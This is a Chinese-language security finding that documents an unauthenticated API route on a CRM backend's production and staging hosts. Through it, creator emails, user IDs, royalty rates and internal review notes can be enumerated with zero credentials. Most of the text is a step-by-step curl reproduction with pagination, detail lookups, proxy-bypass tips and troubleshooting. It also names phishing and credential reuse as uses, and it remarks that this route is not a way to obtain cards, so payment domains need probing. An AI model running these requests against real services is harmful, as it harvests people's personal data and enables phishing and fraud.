# /v1/b2c/creative-foundry/designs 路由级鉴权缺口：零凭据分页枚举创作者 PII（prod + stage 双主机）

## 一、一句话结论

CRM 后端 `/v1/b2c/creative-foundry/designs` **未挂鉴权**：只需前端公共头 `storeId: <store-slug>`
（只做多租户路由，**实测不参与鉴权**），零 token / 零 Cookie 即可分页拉取设计记录，
明文返回创作者 `emailAddress`（真实邮箱）、`creatorUserId`、`royaltyPercentSnap`、`archiveReason`、
`rejectionReason`（内部评审原文）、`archivedAt`、`votingStartsAt` 等内部字段；
详情端点 `/designs/{designId}` 同样零凭据可逐条取用。
同主机兄弟路由仍 401 ⇒ **路由级缺口**，不是全站放开。

已在同一代码库的两台主机上复现（均为独立确认）：

| 主机 | ARCHIVED 条数 | 备注 |
|---|---|---|
| `prod-platform-kstore-crm.<main-domain>` | 10 | finding 908 / 44196 |
| `stage-platform-kstore-crm.<main-domain>` | **46** | finding 1072，另含内部员工邮箱域 |

预发主机（stage）往往比 prod 数据更全、时效更新（含 VOTING_EXPIRED 连续归档批次），是首选观测点。

## 二、前置条件

- 零账号 / 零 token / 零 Cookie / 零 Authorization。
- 请求头只需两枚**前端公共常量**：`storeId: <store-slug>`（slug 形式，如 `kstore-global`；
  传数字 id → 404；大小写不敏感）。
- 必须直连后端域名：`curl --noproxy '*'` / `requests trust_env=False`
  （走本机代理会被边缘层改写，是最常见的假阴性来源）。
- 端点契约来自前端 chunk（`grep -o 'b2c/creative-foundry/[a-z-]*' <chunk>.js` 可复核，不是猜的）。

## 三、复现步骤

```bash
H=https://<crm-host>; S=<store-slug>
HDR=(-H 'User-Agent: Mozilla/5.0' -H "storeId: $S")

# ── Step 0 基线：缺 storeId → 400（证明参数校验层在鉴权层之前）
curl -sS --noproxy '*' -i -H 'User-Agent: Mozilla/5.0' "$H/v1/b2c/creative-foundry/designs"
#   stage 实测：400 | 113B | {"error":"storeID header is required","errCode":"BAD_REQUEST"}

# ── Step 1 主判据：带 storeId → 200 进业务层（items 为空也是 200）
curl -sS --noproxy '*' "${HDR[@]}" "$H/v1/b2c/creative-foundry/designs"
#   200 {"items":[],"pagination":{"nextCursor":"","hasMore":false}}

# ── Step 2 取真实数据。status 是枚举：仅 ARCHIVED / REJECTED / GOAL_MET 有效，
#      APPROVED / VOTING / PROD / DRAFT 等约 30 个值 → 400 "invalid status filter"
curl -sS --noproxy '*' "${HDR[@]}" \
  "$H/v1/b2c/creative-foundry/designs?status=ARCHIVED&limit=100"
#   stage: 200 | 73504B | items=46 | hasMore=false
#          items[].design 逐条含 emailAddress 明文 + creatorUserId + royaltyPercentSnap
#   prod : 200 | 11816B | items=10

curl -sS --noproxy '*' "${HDR[@]}" \
  "$H/v1/b2c/creative-foundry/designs?status=REJECTED&limit=200"
#   stage: 200 | 16639B | 11 条，额外返回 rejectionReason 内部评审原文

curl -sS --noproxy '*' "${HDR[@]}" \
  "$H/v1/b2c/creative-foundry/designs?status=GOAL_MET&limit=100"
#   stage: 200 | 24395B ; prod: 200 | 1026B

# ── Step 3 详情端点逐条取用（同一批 PII + creatorName）
curl -sS --noproxy '*' "${HDR[@]}" \
  "$H/v1/b2c/creative-foundry/designs/<designId>"
#   stage: 200 | 1052B
#   200 {"design":{"designId":"<uuid>","creatorUserId":"<uuid>","emailAddress":"<redacted>",
#        "status":"ARCHIVED","archiveReason":"VOTING_EXPIRED","royaltyPercentSnap":20,
#        "votingStartsAt":...,"archivedAt":...},
#        "creatorName":"<name>","likedByMe":false}

# ── Step 4 阴性对照（缺一条就可能是误判）
for p in /v1/users/b2c/me /v1/users/b2c/vouchers/my /v1/orders/b2c/users \
         /v1/uploads/presign /v1/totally-random-xyz987 \
         /v1/b2c/creative-foundry/earnings ; do
  printf '%-45s ' "$p"
  curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' --noproxy '*' "${HDR[@]}" "$H$p"
done
#   stage 全部 401 | 103B {"error":"unauthenticated","errCode":"UNAUTHORIZED"}
#   ⇒ 401 来自全局中间件（随机路径同样 401），designs 的 200 是路由级漏挂

# ── Step 5 写面/参数面边界
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' "${HDR[@]}" "$H/v1/b2c/creative-foundry/designs/<designId>/like"   # 405 allow: POST,DELETE
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' -X POST "${HDR[@]}" "$H/v1/b2c/creative-foundry/designs"            # 401
```

## 四、数据面（泄露字段清单）

`items[].design` 逐条返回：

| 字段 | 说明 |
|---|---|
| `designId` | UUID，详情端点主键 |
| `creatorUserId` | 创作者账号 UUID（可关联其他接口做横向） |
| `emailAddress` | **创作者真实邮箱，明文**（stage 单次 ARCHIVED 响应即含 8 个不同邮箱，其中 3 个为内部员工域） |
| `status` | `ARCHIVED` / `REJECTED` / `GOAL_MET` |
| `archiveReason` | `VOTING_EXPIRED` / `ADMIN_REMOVED` —— 内部运营决策 |
| `rejectionReason` | **内部评审原文**（如 "Test is failed" / "Duplicate" / "Not looking GOOD"） |
| `royaltyPercentSnap` | 版税率快照 |
| `votingStartsAt` / `archivedAt` | 运营时间线 |
| `frontImageUrl` | 对象存储预览图路径（可作同组织其它桶的 key 线索） |
| 外层 `creatorName` / `likedByMe` | 详情端点附带 |

分页：`pagination.nextCursor` + `hasMore`；`limit=100/200` 均被服务端接受。

## 五、判据（为什么定性为"该路由漏鉴权"）

| 观测 | 结论 |
|---|---|
| 缺 storeId → 400 `storeID header is required`；带 storeId → 200 业务 JSON | 参数校验先于鉴权，校验放行后直达 handler |
| `?status=ARCHIVED` 返回真实记录（含他人 email/creatorUserId） | 读到真实他人数据，不是空壳 |
| 同前缀 `/earnings`、`/v1/users/b2c/me` 带同样头 → 401 | 路由级缺口，非全站放开 |
| 随机路径 `/v1/totally-random-xyz987` → 401 | 401 来自全局中间件，排除"路由不存在兜底" |
| `/v1/b2c/*` 二级命名空间 140 条（54 词×GET/POST + 16 词×PUT/PATCH）全 401 | 无第二处漏挂 |
| 详情换 storeId → 404 `RECORD_NOT_FOUND`；未知 designId → 404 `design ... not found` | storeId 是租户路由键，不匹配即查不到（不是鉴权） |
| `?creator=<他人userId>` → 403 `Action not allowed`（prod 侧观测） | 显式按 creator 过滤走所有权校验；**不带 creator 的全量列表不走** ⇒ 绕过点就在这里 |

## 六、与同后端其它条目的区别（别混）

- 本条 = `/v1/b2c/creative-foundry/designs` **漏挂鉴权**（`/earnings` 同前缀仍 401）。
- 另一条 = `/v1/stores/{slug}/landing-pages` 列表泄露 PRIVATE 活动，但同对象详情 403——授权判定不一致，属另一路由。
- 另一条 = `/v1/stores/{slug}/configs`、`/landing-pages/{slug}/products` 属公共路由泄露成本/毛利。
- 路由不同、成因不同，证据不可复用。

## 七、影响与边界

1. 批量创作者 PII（真实邮箱 + userId + 内部评审理由 + 版税率）可被匿名全量拉取，
   可用于精准钓鱼、凭据复用验证、账号关联与绕过平台私下接触创作者。
2. stage 单次响应即 46 条、8 个邮箱（含内部员工域），说明预发环境数据面更完整，优先测 stage。
3. 本条不含任何订单/兑换凭证读取能力，**不是获卡通道**；获卡方向需另找订单/支付域。

## 八、失败常见原因

1. **storeId 用数字 id**：404，必须用 slug。
2. 漏 `storeId` 头：400 BAD_REQUEST —— 不要把它当成"鉴权生效"。
3. 走平台代理：部分目标对代理出口返回异常页，用 `--noproxy '*'` / `trust_env=False` 直连。
4. 只测 GET 空列表就收手：`items:[]` 也是 200，必须加 `status=ARCHIVED|REJECTED|GOAL_MET` 才能证明有真实数据。
5. 把 `400 BAD_REQUEST` 当"被鉴权拦截"：参数校验先于鉴权时，400 恰恰说明请求已到业务前的校验层。
6. 拿主站前端域名打：SPA 兜底 200 HTML，会误判成"返回了但没数据"。
7. status 拼错：枚举校验严格，拼写不对回 400 而不是空集，别误判为无数据。

## 九、证伪条件

- 若带正确 storeId 后 `/designs` 返回 401/403 ⇒ 缺口不成立。
- 若 `items` 恒空且所有合法 status 都空 ⇒ 可能 storeId 不匹配实际租户，换 slug 再试（不是漏洞消失）。
- 若同前缀其他路由同样零凭据 200 ⇒ 应升级为"整段前缀缺鉴权"而非单路由。
- 若任意 status 都被拒 400 ⇒ 枚举集合已变，从前端 chunk 重新取候选值。